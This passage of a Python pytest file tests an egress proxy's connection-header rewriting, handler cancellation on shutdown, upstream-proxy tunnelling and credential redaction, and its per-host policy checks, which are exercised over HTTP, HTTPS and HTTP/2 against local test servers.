# forwarded request single-shot; ``stop`` cancels handlers still parked in
# a read so they don't leak past the loop.
# ---------------------------------------------------------------------------


def test_force_connection_close_replaces_hop_by_hop_headers() -> None:
    """``_force_connection_close`` collapses connection headers to one ``close``.

    The header block the proxy forwards upstream MUST carry exactly one
    ``Connection: close`` and none of the client's keep-alive-flavored
    hop-by-hop headers (``Connection`` / ``Proxy-Connection`` /
    ``Keep-Alive``). If any survived, a keep-alive upstream would hold the
    socket open and ``_relay_response`` would block until its timeout
    instead of returning at end-of-body. The directive must also land in
    the header section (before the blank-line separator), not after it.
    """
    headers = (
        b"Host: example.com\r\n"
        b"Connection: keep-alive\r\n"
        b"Proxy-Connection: keep-alive\r\n"
        b"Keep-Alive: timeout=5, max=100\r\n"
        b"User-Agent: probe\r\n"
        b"\r\n"
    )

    out = EgressProxy._force_connection_close(headers)

    head, sep, _body = out.partition(b"\r\n\r\n")
    assert sep == b"\r\n\r\n", "header block must retain its blank-line terminator"
    lines = head.split(b"\r\n")
    # Exactly one Connection header, and it is the forced close.
    connection_lines = [ln for ln in lines if ln.lower().startswith(b"connection:")]
    assert connection_lines == [b"Connection: close"], connection_lines
    # None of the keep-alive-flavored hop-by-hop headers survived.
    assert not any(ln.lower().startswith(b"proxy-connection:") for ln in lines)
    assert not any(ln.lower().startswith(b"keep-alive:") for ln in lines)
    # Unrelated headers are preserved untouched.
    assert b"Host: example.com" in lines
    assert b"User-Agent: probe" in lines


@pytest.mark.asyncio
async def test_forwarded_request_is_single_shot_connection_close(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """A keep-alive client request reaches the upstream as ``Connection: close``.

    End-to-end proof that ``_force_connection_close`` is wired into the
    forward path: the client asks for keep-alive, but the upstream — the
    real network peer the proxy talks to — must receive exactly one
    ``Connection: close`` so it closes after the response and the relay
    gets a prompt EOF. A regression here reintroduces the git-over-proxy
    hang.
    """
    cert_path, key_path, _ = ca_paths
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
    )
    proxy_port = await proxy.start_tcp()
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", proxy_port)
        request = (
            f"GET http://127.0.0.1:{upstream_port}/probe HTTP/1.1\r\n"
            f"Host: 127.0.0.1:{upstream_port}\r\n"
            "Connection: keep-alive\r\n"
            "Keep-Alive: timeout=5\r\n"
            "\r\n"
        ).encode("latin-1")
        writer.write(request)
        await writer.drain()
        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()
        with contextlib.suppress(Exception):
            await writer.wait_closed()
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Request did not complete through proxy: {response[:200]!r}"
    assert len(captured) == 1, "Upstream should have received exactly one request"
    # The client's keep-alive was rewritten to a single close upstream.
    assert captured[0].connection == ["close"], captured[0].connection


@pytest.mark.asyncio
async def test_stop_cancels_in_flight_connection_handlers(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """``stop`` cancels handlers parked in a read instead of leaking them.

    A client that connects but sends no request line leaves
    ``_handle_client`` parked in its 30 s readline. Without explicit
    cancellation in ``stop`` such handlers outlive the event loop and the
    interpreter prints "Task was destroyed but it is pending" on teardown.
    The test parks two handlers, stops the proxy, and asserts the tracked
    set is drained and every handler task reached a terminal (done) state.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(parse_rules(["GET example.com/**"]), cert_path, key_path)
    port = await proxy.start_tcp()

    socks = [socket.create_connection(("127.0.0.1", port)) for _ in range(2)]
    try:
        # Wait (event-driven, not a fixed sleep) until the server has
        # accepted both connections and registered their handler tasks.
        async def _both_parked() -> list[asyncio.Task[None]]:
            while True:
                parked = [t for t in proxy._client_tasks if not t.done()]
                if len(parked) == 2:
                    return parked
                await asyncio.sleep(0)

        # Two connections opened -> exactly two parked handlers; a
        # different count would mean accept-time tracking (_client_connected)
        # dropped or duplicated a handler.
        parked = await asyncio.wait_for(_both_parked(), timeout=5)

        await proxy.stop()

        # Every previously-parked handler must be terminal (done) the moment
        # stop() returns. This is the real regression detector: the handlers
        # are blocked in a 30 s readline, so without stop()'s cancel/gather
        # loop they would still be pending here (and leak past the loop as
        # "Task was destroyed but it is pending"). They finish done-not-
        # cancelled because _handle_client's finally swallows the injected
        # CancelledError while closing the writer — but they only got to run
        # that cleanup because stop() cancelled them.
        assert all(t.done() for t in parked)
    finally:
        for s in socks:
            s.close()


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("proxy_url", "expected_status"),
    [
        ("http://127.0.0.1:{port}", 200),
        ("http://proxy-user:proxy-secret\uff0fvalue@proxy.example:8080", 502),
        ("http://proxy-user:proxy-secret@proxy.example:proxy-secret", 502),
    ],
    ids=["tunnel", "malformed-authority", "invalid-port"],
)
async def test_http_request_with_upstream_proxy(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
    proxy_url: str,
    expected_status: int,
) -> None:
    """Tunnel allowed requests; keep invalid proxy credentials out of responses and logs."""
    cert_path, key_path, _ = ca_paths
    seen: list[bytes] = []

    async def upstream_proxy(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        seen.append(await reader.readuntil(b"\r\n\r\n"))
        writer.write(b"HTTP/1.1 200 Connection established\r\n\r\n")
        seen.append(await reader.readuntil(b"\r\n\r\n"))
        writer.write(b"HTTP/1.1 200 OK\r\nContent-Length: 6\r\nConnection: close\r\n\r\nvia-up")
        await writer.drain()
        writer.close()

    server = await asyncio.start_server(upstream_proxy, "127.0.0.1", 0)
    monkeypatch.setenv("http_proxy", proxy_url.format(port=server.sockets[0].getsockname()[1]))
    caplog.set_level("DEBUG", logger="omnigent.inner.egress.proxy")
    monkeypatch.setattr(
        asyncio.get_event_loop(),
        "getaddrinfo",
        _stub_getaddrinfo_resolving(
            {"allowed.example.com": "93.184.216.34", "127.0.0.1": "127.0.0.1"}
        ),
    )
    proxy = EgressProxy(parse_rules(["GET allowed.example.com/**"]), cert_path, key_path)
    port = await proxy.start_tcp()
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        writer.write(
            b"GET http://allowed.example.com/x HTTP/1.1\r\nHost: allowed.example.com\r\n\r\n"
        )
        await writer.drain()
        response = await asyncio.wait_for(reader.read(), timeout=5)
        writer.close()
        await writer.wait_closed()
    finally:
        await proxy.stop()
        server.close()
        await server.wait_closed()

    assert response.startswith(f"HTTP/1.1 {expected_status} ".encode())
    if expected_status == 200:
        assert response.endswith(b"via-up")
        assert seen[0].startswith(b"CONNECT 93.184.216.34:80 HTTP/1.1")
        assert seen[1].startswith(b"GET /x HTTP/1.1")
    else:
        assert b"Invalid upstream proxy configuration" in response
        assert not seen
        for credential in ("proxy-user", "proxy-secret"):
            assert credential.encode() not in response
            assert credential not in caplog.text


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("request_host", "resolved_ip"),
    [("blocked.example.com", "93.184.216.34"), ("allowed.example.com", "10.0.0.5")],
    ids=["rule-denied", "private-destination"],
)
async def test_denied_request_never_contacts_upstream_proxy(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    request_host: str,
    resolved_ip: str,
) -> None:
    """Rule and private-IP denials return 403 before any upstream proxy dial."""
    cert_path, key_path, _ = ca_paths
    contacted: list[bool] = []

    async def upstream_proxy(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        contacted.append(True)
        writer.close()

    server = await asyncio.start_server(upstream_proxy, "127.0.0.1", 0)
    monkeypatch.setenv("http_proxy", f"http://127.0.0.1:{server.sockets[0].getsockname()[1]}")
    monkeypatch.setattr(
        asyncio.get_event_loop(),
        "getaddrinfo",
        _stub_getaddrinfo_resolving({request_host: resolved_ip}),
    )
    proxy = EgressProxy(parse_rules(["GET allowed.example.com/**"]), cert_path, key_path)
    port = await proxy.start_tcp()
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        writer.write(
            f"GET http://{request_host}/x HTTP/1.1\r\nHost: {request_host}\r\n\r\n".encode()
        )
        await writer.drain()
        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()
    finally:
        await proxy.stop()
        server.close()

    assert b"403 Forbidden" in response
    assert not contacted


@pytest.mark.parametrize("host", ["agent.example.com", "192.0.2.10"])
@pytest.mark.parametrize("protocol", ["http", "https", "h2"])
async def test_host_policy_is_live_and_isolated(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    host: str,
    protocol: str,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    port = 80 if protocol == "http" else 443
    grants = [{(host, port)}, set()]
    checks = [Mock(side_effect=lambda h, p, owned=owned: (h, p) in owned) for owned in grants]
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    async def open_local(request_host, connect_host, request_port, ssl_ctx=None):
        assert (request_host, connect_host, request_port) == (host, host, port)
        assert (ssl_ctx is not None) == (protocol != "http")
        return await asyncio.open_connection("127.0.0.1", upstream_port)

    monkeypatch.setattr(proxy_module, "_open_upstream", open_local)
    proxies = [
        EgressProxy(
            parse_rules([f"GET {host}:{port}/allowed"]),
            cert_path,
            key_path,
            block_private_destinations=False,
            host_policy_check=checks[index],
            credential_rewrites=[
                CredentialRewriteRule(host=host, scheme="bearer", real_secret=f"secret-{index}")
            ],
        )
        for index in range(2)
    ]
    # Keep IP policy coverage independent of the existing lack of IP SAN certificates.
    for proxy in proxies:
        monkeypatch.setattr(
            proxy._cert_cache,
            "get_ssl_context",
            lambda _: HostCertCache(cert_path, key_path).get_ssl_context("agent.example.com"),
        )
    ports = [await proxy.start_tcp() for proxy in proxies]

    async def request(index: int, method: str = "GET", path: str = "/allowed") -> bytes:
        if protocol == "h2":
            headers, _, _ = await asyncio.to_thread(
                _h2_client_exchange,
                ports[index],
                host,
                "agent.example.com",
                bundle_path,
                [
                    (":method", method),
                    (":scheme", "https"),
                    (":authority", host),
                    (":path", path),
                ],
            )
            return headers[":status"].encode()
        if protocol == "https":
            return await asyncio.to_thread(
                https_connect_request,
                ports[index],
                host,
                "agent.example.com",
                bundle_path,
                f"{method} {path} HTTP/1.1\r\nHost: {host}\r\n\r\n".encode(),
            )
        return await asyncio.to_thread(
            plain_http_proxy_request,
            ports[index],
            f"{method} http://{host}{path} HTTP/1.1\r\nHost: {host}\r\n\r\n".encode(),
        )

    async def denied(index: int) -> bytes:
        if protocol == "http":
            return await request(index)
        return await asyncio.to_thread(
            plain_http_proxy_request,
            ports[index],
            f"CONNECT {host} HTTP/1.1\r\nHost: {host}\r\n\r\n".encode(),
        )

    try:
        assert b"200" in await request(0)
        assert b"403" in await denied(1)
        assert [entry.authorization for entry in captured] == ["Bearer secret-0"]
        grants[0].clear()
        grants[1].add((host, port))
        assert b"403" in await denied(0)
        assert b"200" in await request(1)
        assert [entry.authorization for entry in captured] == [
            "Bearer secret-0",
            "Bearer secret-1",
        ]
        for method, path in [("POST", "/allowed"), ("GET", "/forbidden")]:
            calls_before = checks[1].call_count
            assert b"403" in await request(1, method, path)
            assert checks[1].call_count - calls_before == (0 if protocol == "http" else 1)
        assert len(captured) == 2
        for check in checks:
            assert check.call_args_list
            assert all(call.args == (host, port) for call in check.call_args_list)
    finally:
        for proxy in proxies:
            await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


@pytest.mark.parametrize("protocol", ["http", "connect", "https", "h2"])
@pytest.mark.parametrize("failure", [False, RuntimeError("private policy detail"), 1])
async def test_host_policy_failure_denies_before_upstream(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    protocol: str,
    failure: object,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    host, port = "agent.example.com", 8443
    decisions = ([True] if protocol in {"https", "h2"} else []) + [failure]
    check = Mock(side_effect=decisions)
    proxy = EgressProxy(
        parse_rules([f"GET {host}:{port}/allowed"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        host_policy_check=check,
    )
    opener = AsyncMock(side_effect=AssertionError("must not dial"))
    monkeypatch.setattr(proxy_module, "_open_upstream", opener)
    proxy_port = await proxy.start_tcp()
    try:
        if protocol == "h2":
            headers, body, _ = await asyncio.to_thread(
                _h2_client_exchange,
                proxy_port,
                f"{host}:{port}",
                host,
                bundle_path,
                [
                    (":method", "GET"),
                    (":scheme", "https"),
                    (":authority", f"{host}:{port}"),
                    (":path", "/allowed"),
                ],
            )
            response = headers[":status"].encode() + body
        elif protocol == "https":
            response = await asyncio.to_thread(
                https_connect_request,
                proxy_port,
                f"{host}:{port}",
                host,
                bundle_path,
                f"GET /allowed HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n".encode(),
            )
        else:
            target = f"{host}:{port}" if protocol == "connect" else f"http://{host}:{port}/allowed"
            method = "CONNECT" if protocol == "connect" else "GET"
            response = await asyncio.to_thread(
                plain_http_proxy_request,
                proxy_port,
                f"{method} {target} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n".encode(),
            )
        assert b"403" in response
        assert b"private policy detail" not in response
        opener.assert_not_awaited()
        assert check.call_count == len(decisions)
        assert all(call.args == (host, port) for call in check.call_args_list)
    finally:
        await proxy.stop()


@pytest.mark.parametrize("host", ["agent.example.com", "192.0.2.10"])
@pytest.mark.parametrize("fail_after_first", [False, True])
async def test_host_policy_rechecks_later_h2_streams(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    host: str,
    fail_after_first: bool,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    grants = {(host, 443)}
    received_paths: list[str] = []
    calls: list[tuple[str, int]] = []

    def allows(request_host: str, request_port: int) -> bool:
        calls.append((request_host, request_port))
        if fail_after_first and not grants:
            raise RuntimeError("policy unavailable")
        return (request_host, request_port) in grants

    async def upstream_handler(reader, writer):
        connection = h2.connection.H2Connection(
            config=h2.config.H2Configuration(client_side=False, header_encoding="utf-8")
        )
        connection.initiate_connection()
        writer.write(connection.data_to_send())
        await writer.drain()
        try:
            while data := await reader.read(65536):
                for event in connection.receive_data(data):
                    if isinstance(event, h2.events.RequestReceived):
                        received_paths.append(dict(event.headers)[":path"])
                        grants.clear()
                        connection.send_headers(event.stream_id, [(":status", "200")])
                        connection.send_data(event.stream_id, b"admitted", end_stream=True)
                writer.write(connection.data_to_send())
                await writer.drain()
        finally:
            writer.close()
            await writer.wait_closed()

    context = HostCertCache(cert_path, key_path).get_ssl_context("agent.example.com")
    context.set_alpn_protocols(["h2"])
    upstream = await asyncio.start_server(upstream_handler, "127.0.0.1", 0, ssl=context)
    upstream_port = upstream.sockets[0].getsockname()[1]
    proxy = EgressProxy(
        parse_rules([f"GET {host}:443/allowed"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
        host_policy_check=allows,
    )
    monkeypatch.setattr(proxy._cert_cache, "get_ssl_context", lambda _: context)

    async def open_local(request_host, connect_host, port, ssl_ctx):
        assert (request_host, connect_host, port) == (host, host, 443)
        return await asyncio.open_connection(
            "127.0.0.1", upstream_port, ssl=ssl_ctx, server_hostname="agent.example.com"
        )

    monkeypatch.setattr(proxy_module, "_open_upstream", open_local)
    proxy_port = await proxy.start_tcp()
    headers = [
        (":method", "GET"),
        (":scheme", "https"),
        (":authority", host),
        (":path", "/allowed"),
    ]
    try:
        responses = await asyncio.to_thread(
            h2_client_multi_stream_exchange,
            proxy_port,
            host,
            "agent.example.com",
            bundle_path,
            [(headers, b"")] * 3,
            sequential=True,
        )
        assert [response[0][":status"] for response in responses] == ["200", "403", "403"]
        assert responses[0][1] == b"admitted"
        assert received_paths == ["/allowed"]
        assert calls == [(host, 443)] * 4
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


@pytest.mark.parametrize(
    "guard", ["host", "port", "method", "path", "private", "credential", "auth"]
)
async def test_host_policy_cannot_override_existing_guards(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    guard: str,
) -> None:
    cert_path, key_path, _ = ca_paths
    host = "agent.example.com"
    check = Mock(return_value=True)
    proxy = EgressProxy(
        parse_rules([f"GET {host}:80/allowed"]),
        cert_path,
        key_path,
        block_private_destinations=guard == "private",
        auth_token="proxy-token" if guard == "auth" else None,
        credential_rewrites=[
            CredentialRewriteRule(
                host="other.example.com",
                scheme="bearer",
                real_secret="other-secret",
                synthetic=f"{SYNTHETIC_CREDENTIAL_PREFIX}other",
            )
        ],
        host_policy_check=check,
    )
    opener = AsyncMock(side_effect=AssertionError("must not dial"))
    monkeypatch.setattr(proxy_module, "_open_upstream", opener)
    monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", resolve_to_ips(["127.0.0.1"]))
    request_host = "other.example.com" if guard == "host" else host
    port = 8080 if guard == "port" else 80
    method = "POST" if guard == "method" else "GET"
    path = "/forbidden" if guard == "path" else "/allowed"
    auth = (
        f"Authorization: Bearer {SYNTHETIC_CREDENTIAL_PREFIX}other\r\n"
        if guard == "credential"
        else ""
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await asyncio.to_thread(
            plain_http_proxy_request,
            proxy_port,
            (
                f"{method} http://{request_host}:{port}{path} HTTP/1.1\r\n"
                f"Host: {request_host}\r\n{auth}\r\n"
            ).encode(),
        )
        assert (b"407" if guard == "auth" else b"403") in response
        opener.assert_not_awaited()
        assert check.call_count == (1 if guard in {"private", "credential"} else 0)
    finally:
        await proxy.stop()


@pytest.mark.parametrize("installed", [False, True])
@pytest.mark.parametrize("protocol", ["http", "https", "h2"])
async def test_host_policy_preserves_destination_pinning_and_absent_path(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    installed: bool,
    protocol: str,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    host = "agent.example.com"
    port = 80 if protocol == "http" else 443
    check = Mock(return_value=True)
    proxy_dispatch = Mock(wraps=proxy_module.host_policy_allows)
    h2_dispatch = Mock(wraps=http2_module.host_policy_allows)
    monkeypatch.setattr(proxy_module, "host_policy_allows", proxy_dispatch)
    monkeypatch.setattr(http2_module, "host_policy_allows", h2_dispatch)
    proxy = EgressProxy(
        parse_rules([f"GET {host}:{port}/allowed"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        host_policy_check=check if installed else None,
    )
    captured: list[_CapturedRequest] = []
    upstream_context = (
        HostCertCache(cert_path, key_path).get_ssl_context(host) if protocol != "http" else None
    )
    upstream = await _start_capturing_upstream(captured, upstream_context)
    upstream_port = upstream.sockets[0].getsockname()[1]
    resolver = AsyncMock(side_effect=resolve_to_ips(["93.184.216.34"]))
    monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", resolver)

    async def open_local(request_host, connect_host, request_port, ssl_ctx=None):
        assert (request_host, connect_host, request_port) == (host, "93.184.216.34", port)
        assert (ssl_ctx is not None) == (protocol != "http")
        return await asyncio.open_connection(
            "127.0.0.1", upstream_port, ssl=ssl_ctx, server_hostname=host if ssl_ctx else None
        )

    opener = AsyncMock(side_effect=open_local)
    monkeypatch.setattr(proxy_module, "_open_upstream", opener)
    proxy_port = await proxy.start_tcp()
    try:
        if protocol == "h2":
            headers = [
                (":method", "GET"),
                (":scheme", "https"),
                (":authority", host),
                (":path", "/allowed"),
            ]
            # A TLS HTTP/1 upstream exercises separate pinned dials for H2 fallback streams.
            responses = await asyncio.to_thread(
                h2_client_multi_stream_exchange,
                proxy_port,
                host,
                host,
                bundle_path,
                [(headers, b"")] * 2,
                sequential=True,
            )
            assert [response[0][":status"] for response in responses] == ["200", "200"]
        elif protocol == "https":
            response = await asyncio.to_thread(
                https_connect_request,
                proxy_port,
                host,
                host,
                bundle_path,
                f"GET /allowed HTTP/1.1\r\nHost: {host}\r\n\r\n".encode(),
            )
            assert b"200 OK" in response
        else:
            response = await asyncio.to_thread(
                plain_http_proxy_request,
                proxy_port,
                f"GET http://{host}/allowed HTTP/1.1\r\nHost: {host}\r\n\r\n".encode(),
            )
            assert b"200 OK" in response
        requests = 2 if protocol == "h2" else 1
        assert len(captured) == opener.await_count == requests
        # CONNECT validates once; each actual upstream dial validates and pins again.
        assert resolver.await_count == requests + (protocol != "http")
        assert proxy_dispatch.call_count == int(installed) * (2 if protocol == "https" else 1)
        assert h2_dispatch.call_count == int(installed) * (2 if protocol == "h2" else 0)
        assert check.call_count == proxy_dispatch.call_count + h2_dispatch.call_count
        assert all(call.args == (host, port) for call in check.call_args_list)
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


async def test_host_policy_revocation_allows_admitted_https_dial_to_finish(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    host = "agent.example.com"
    grants = {(host, 443)}
    check = Mock(side_effect=lambda host, port: (host, port) in grants)
    proxy = EgressProxy(
        parse_rules([f"GET {host}:443/allowed"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
        host_policy_check=check,
    )
    captured: list[_CapturedRequest] = []
    upstream_context = HostCertCache(cert_path, key_path).get_ssl_context(host)
    upstream = await _start_capturing_upstream(captured, upstream_context)
    upstream_port = upstream.sockets[0].getsockname()[1]

    async def open_local(request_host, connect_host, port, ssl_ctx):
        assert (request_host, connect_host, port) == (host, host, 443)
        assert check.call_count == 2
        # Revoke after CONNECT and request admission, before the actual upstream dial.
        grants.clear()
        return await asyncio.open_connection(
            "127.0.0.1", upstream_port, ssl=ssl_ctx, server_hostname=host
        )

    opener = AsyncMock(side_effect=open_local)
    monkeypatch.setattr(proxy_module, "_open_upstream", opener)
    proxy_port = await proxy.start_tcp()
    request = f"GET /allowed HTTP/1.1\r\nHost: {host}\r\n\r\n".encode()
    try:
        response = await asyncio.to_thread(
            https_connect_request, proxy_port, host, host, bundle_path, request
        )
        assert b"200 OK" in response
        assert not grants
        response = await asyncio.to_thread(
            https_connect_request, proxy_port, host, host, bundle_path, request
        )
        assert b"403 Forbidden" in response
        assert check.call_count == 3
        assert len(captured) == 1
        opener.assert_awaited_once()
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()
